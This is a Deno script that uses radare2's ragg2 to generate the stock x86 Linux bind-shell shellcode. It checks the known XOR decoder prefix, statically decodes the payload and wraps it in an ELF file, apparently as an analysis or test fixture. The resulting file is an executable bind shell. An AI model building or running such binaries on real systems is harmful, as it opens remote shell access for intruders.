// Statically unpack ragg2's fixed x86/Linux bind sample; no shellcode is executed.
const target = "ragg-bind-decoded-x86";
try {
  await Deno.stat(target);
  throw Error(`preserve existing fixture: ${target}`);
} catch (error) {
  if (!(error instanceof Deno.errors.NotFound)) throw error;
}
const generated = await new Deno.Command("ragg2", {
  args: ["-a", "x86", "-b", "32", "-k", "linux", "-i", "bind", "-r"],
}).output();
if (!generated.success) throw Error(new TextDecoder().decode(generated.stderr));
const bytes = generated.stdout;
const hex = (data: Uint8Array) =>
  Array.from(data, (value) => value.toString(16).padStart(2, "0")).join("");
if (
  hex(bytes.slice(0, 24)) !==
    "33c983e9ebd9eed97424f45b817313819c95e983ebfce2f4" || bytes.length < 108
) {
  throw Error(
    "ragg2 bind decoder changed; review the unpacking before regenerating",
  );
}
const payload = bytes.slice(24, 108);
for (let index = 0; index < payload.length; index++) {
  payload[index] ^= bytes[15 + index % 4];
}
const wrapped = await new Deno.Command("ragg2", {
  args: [
    "-a",
    "x86",
    "-b",
    "32",
    "-k",
    "linux",
    "-B",
    hex(payload),
    "-f",
    "elf",
    "-o",
    target,
  ],
}).output();
if (!wrapped.success) throw Error(new TextDecoder().decode(wrapped.stderr));
